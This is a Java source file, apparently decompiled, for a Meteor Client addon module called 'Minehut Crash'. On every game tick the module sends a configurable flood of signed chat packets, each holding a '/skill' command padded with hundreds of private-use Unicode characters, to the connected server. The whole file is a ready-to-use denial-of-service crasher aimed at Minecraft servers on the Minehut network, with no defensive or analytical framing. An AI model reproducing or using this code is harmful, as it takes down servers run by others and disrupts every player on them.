package com.x310.clarity.modules.crashers;

import com.x310.clarity.Main;
import java.time.Instant;
import meteordevelopment.meteorclient.events.game.GameLeftEvent;
import meteordevelopment.meteorclient.events.world.TickEvent;
import meteordevelopment.meteorclient.mixin.ClientPlayNetworkHandlerAccessor;
import meteordevelopment.meteorclient.settings.BoolSetting;
import meteordevelopment.meteorclient.settings.IntSetting;
import meteordevelopment.meteorclient.settings.Setting;
import meteordevelopment.meteorclient.settings.SettingGroup;
import meteordevelopment.meteorclient.systems.modules.Module;
import meteordevelopment.orbit.EventHandler;
import net.minecraft.class_2797;
import net.minecraft.class_634;
import net.minecraft.class_7469;
import net.minecraft.class_7608;
import net.minecraft.class_7637;
import net.minecraft.class_3515.class_7426;

public class SkillCrash2 extends Module {
   private final SettingGroup sg;
   private final Setting<Boolean> disableOnLeave;
   private final Setting<Integer> amount;
   private final Setting<Integer> buffer;

   @EventHandler
   private void onGameLeft(GameLeftEvent event) {
      if ((Boolean)this.disableOnLeave.get()) {
         this.toggle();
      }

   }

   public SkillCrash2() {
      super(Main.CRASH_GROUP, "Minehut Crash", "Spams ChatMessageC2SPacket packets with /skill and big amount of bytes.");
      this.sg = this.settings.createGroup("Command Exec");
      this.disableOnLeave = this.sg.add(((BoolSetting.Builder)((BoolSetting.Builder)((BoolSetting.Builder)(new BoolSetting.Builder()).name("disable-on-leave")).description("Disables spam when you leave a server.")).defaultValue(true)).build());
      this.amount = this.sg.add(((IntSetting.Builder)((IntSetting.Builder)((IntSetting.Builder)(new IntSetting.Builder()).name("Amount")).description("Packets per tick.")).defaultValue(15)).min(1).max(100).sliderMax(100).build());
      this.buffer = this.sg.add(((IntSetting.Builder)((IntSetting.Builder)((IntSetting.Builder)(new IntSetting.Builder()).name("Buffer")).description("Spam buffer size.")).defaultValue(248)).min(1).max(249).sliderMax(249).build());
   }

   @EventHandler
   private void onTick(TickEvent.Post event) {
      if (this.mc.field_1724 != null && this.mc.method_1562() != null) {
         class_634 handler = this.mc.method_1562();
         String spam = "/skill " + "\ue400".repeat((Integer)this.buffer.get());
         Instant instant = Instant.now();
         long l = class_7426.method_43531();
         class_7637.class_7816 lastSeenMessages = ((ClientPlayNetworkHandlerAccessor)handler).getLastSeenMessagesCollector().method_46266();
         class_7469 messageSignatureData = ((ClientPlayNetworkHandlerAccessor)handler).getMessagePacker().pack(new class_7608(spam, instant, l, lastSeenMessages.comp_1073()));

         for(int i = 0; i < (Integer)this.amount.get(); ++i) {
            handler.method_52787(new class_2797(spam, instant, l, messageSignatureData, lastSeenMessages.comp_1074()));
         }

      }
   }
}
